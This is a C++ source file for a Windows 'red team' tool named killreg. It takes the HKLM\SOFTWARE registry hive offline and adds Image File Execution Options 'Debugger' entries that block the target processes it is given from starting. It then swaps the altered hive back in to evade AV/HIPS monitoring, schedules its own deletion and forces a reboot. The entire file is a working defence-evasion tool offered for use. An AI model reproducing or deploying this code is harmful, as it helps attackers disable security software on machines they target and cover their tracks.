/**
 * \file    killreg.cpp
 * \brief   This file contains the 'main' function. Program execution begins and ends there.
 * \author  Red Team (Denys Shavrovskyi)
 *
 * Revision History:
 * \date
 *
 */
#include "pch.h"

constexpr bool should_do_external_command = true;

bool enable_privileges()
{
	LPCWSTR privileges[] = { SE_BACKUP_NAME, SE_RESTORE_NAME, SE_SHUTDOWN_NAME };
	for (auto privilege : privileges)
	{
		if (!utils::set_privilege(privilege))
		{
			std::wcout << L"set_privilege() failed for => " << privilege << std::endl;
			return false;
		}
	}
	return true;
}
 
#if defined(_DEBUG)
void debug_attach()
{
	std::wstring message = L"Attach now, ProcessId => " + std::to_wstring(::GetCurrentProcessId());

	MessageBox(nullptr, message.c_str(), L"Ready for debug", MB_OK);
}
#endif //_DEBUG

void schedule_selfdeletion()
{
	std::wstring buffer(UNICODE_STRING_MAX_CHARS, UNICODE_NULL);
	DWORD bufferSize = static_cast<DWORD>(buffer.size());
	if (0 == ::QueryFullProcessImageName(::GetCurrentProcess(), 0, buffer.data(), &bufferSize))
	{
		utils::print_error_code(L"QueryFullProcessImageName() failed => ", ::GetLastError());
		return;
	}

	buffer.resize(wcsnlen_s(buffer.c_str(), buffer.size()));

	// Selfdeletion on reboot
	if (!::MoveFileEx(buffer.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT))
	{
		utils::print_error_code(L"MoveFileEx() failed => ", ::GetLastError());
		return;
	}
	return;
};

int _cdecl wmain(int argc, wchar_t* argv[])
{
	setlocale(LC_ALL, "");

	// Check input parameters
	if (argc < 2)
	{
		std::wcout << L"Invalid argument count, expected >= 3, => " << std::filesystem::path(argv[0]).filename() << \
			L" <HWID>" << L" <process_name1>" << L" ...<process_nameN>" << std::endl;

		return EXIT_FAILURE;
	}

	std::wstring params;
	for (byte i = 1; i < argc; ++i)
	{
		params += L" ";
		params += argv[i];
	}

	std::wcout << L"Execute() => " << std::filesystem::path(argv[0]).filename() << params.c_str() << std::endl;

	// Enable all required privileges
	if (!enable_privileges())
		return EXIT_FAILURE;

	if (!com::check_hwid(argv[1]))
	{
		std::wcout << L"CheckHWID failed => " << std::filesystem::path(argv[0]).filename() << params.c_str() << std::endl;
		return EXIT_FAILURE;
	}

#if defined(_DEBUG)
	debug_attach();
#endif //_DEBUG

	// Get temporary folder path
	std::wstring dumpKeysPath(MAX_PATH, UNICODE_NULL);
	if (!utils::get_temp_path(dumpKeysPath))
		return EXIT_FAILURE;

	// Save original HKEY_LOCAL_MACHINE\\SOFTWARE hive
	utils::wstring_path_deleter oldHklmSofwarePath = dumpKeysPath + utils::random_file_name().c_str();
	reg::RegSaver keySaver(HKEY_LOCAL_MACHINE, L"SOFTWARE", oldHklmSofwarePath.c_str());
	
	LSTATUS status = keySaver.SaveKey(should_do_external_command);
	if (NO_ERROR != status)
	{
		utils::print_error_code(L"RegSaveKey() failed => ", status);
		return utils::RaiseHardError();
	}

	// Load original HKEY_LOCAL_MACHINE\\SOFTWARE into temporary TEMP_KEY_NAME subkey
	std::wstring temp_key_name = utils::temp_key_name();
	reg::RegLoader loader(HKEY_LOCAL_MACHINE, temp_key_name.c_str(), oldHklmSofwarePath.c_str());

	status = loader.LoadKey(should_do_external_command);
	if (NO_ERROR != status)
	{
		utils::print_error_code(L"loader.LoadKey() failed => ", status);
		return EXIT_FAILURE;
	}

#if 0
	// Rename "Image File Execution Options" key (in TEMP key hive) to "IFEO" key name (for preventing AV/HIPS software mask matching during key manipulation)
	CRegKey tempParentKey;
	status = tempParentKey.Open(HKEY_LOCAL_MACHINE, IFEO_TEMP_PARENT_NAME);
	if (NO_ERROR != status)
	{
		utils::print_error_code(L"CRegKey::Open(HKEY_LOCAL_MACHINE\\IFEO_TEMP_PARENT_NAME) failed => ", status);
		return EXIT_FAILURE;
	}

	utils::RegRenamer renamer(tempParentKey, IFEO_OLDKEY_NAME, IFEO_NEWKEY_NAME);
	status = renamer.RenameKey();
	if (NO_ERROR != status)
	{
		utils::print_error_code(L"RegRenamer::RenameKey() failed => ", status);
		return EXIT_FAILURE;
	}
#endif

	byte success_count = 0;
	for (byte i = 2; i < argc; ++i)
	{
#if 0
		if (!utils::IsProcessRunning(argv[i]))
			continue;
#endif
		// TEMP_KEY_NAME\  
		std::wstring targetKey = temp_key_name.c_str();
		targetKey += OBJ_NAME_PATH_SEPARATOR;
		
		// Create target subkey in "Image File Execution Options" subkey (temporary created hive)
		targetKey += IFEO_KEY_PATH;
		targetKey += argv[i];

		CRegKey ifeoTempKey;
		status = ifeoTempKey.Create(HKEY_LOCAL_MACHINE, targetKey.c_str());
		if (NO_ERROR != status)
		{
			std::error_code error_code = std::error_code(status, std::system_category());
			std::wcout << L"CRegKey::Create(IFEO_TEMP_NEWKEY_PATH failed =>" << error_code.message().c_str() << L"for param" << argv[i] << std::endl;
			continue;
		}

		// Create target value name and set value data
		status = ifeoTempKey.SetStringValue(L"Debugger", L"rundll32.exe");
		if (NO_ERROR != status)
		{
			std::error_code error_code = std::error_code(status, std::system_category());
			std::wcout << L"CRegKey::SetStringValue() failed => " << error_code.message().c_str() << L"for param" << argv[i] << std::endl;
			continue;
		}
		++success_count;
	}

	if (0 == success_count)
	{
		utils::print_error_code(L"Setup() IFEO_KEY_PATH failed => ", ERROR_INVALID_BLOCK);
		return EXIT_FAILURE;
	}

#if 0
	// Rollback renaming "Image File Execution Options" key to "IFEO" key name
	status = renamer.UnRenameKey();
	if (NO_ERROR != status)
	{
		utils::print_error_code(L"RegRenamer::UnRenameKey() failed => ", status);
		return EXIT_FAILURE;
	}
#endif

	utils::wstring_path_deleter newHklmSoftwarePath = dumpKeysPath + utils::random_file_name();

	// Save modified HKEY_LOCAL_MACHINE\\TEMP_KEY_NAME hive to the new temporary file
	reg::RegSaver keySaverNew(HKEY_LOCAL_MACHINE, temp_key_name.c_str(), newHklmSoftwarePath.c_str());
	
	status = keySaverNew.SaveKey(should_do_external_command);
	if (NO_ERROR != status)
	{
		utils::print_error_code(L"RegSaveKey(NEW_SoftwarePath) failed => ", status);
		return EXIT_FAILURE;
	}

	status = loader.UnLoadKey();
	if (NO_ERROR != status)
	{
		utils::print_error_code(L"loader.UnLoadKey() failed => ", status);
	}

	// Replace HKEY_LOCAL_MACHINE\\SOFTWARE hive with new one HKEY_LOCAL_MACHINE\\TEMP_KEY_NAME hive (from the dump file)
	reg::RegRestorer restorer(HKEY_LOCAL_MACHINE, L"SOFTWARE", newHklmSoftwarePath.c_str());
	status = restorer.RestoreKey(should_do_external_command);
	if (NO_ERROR != status)
	{
		utils::print_error_code(L"RestoreKey() failed => ", status);
		return EXIT_FAILURE;
	}

	schedule_selfdeletion();
	return utils::ShutdownSystemAndReboot();
}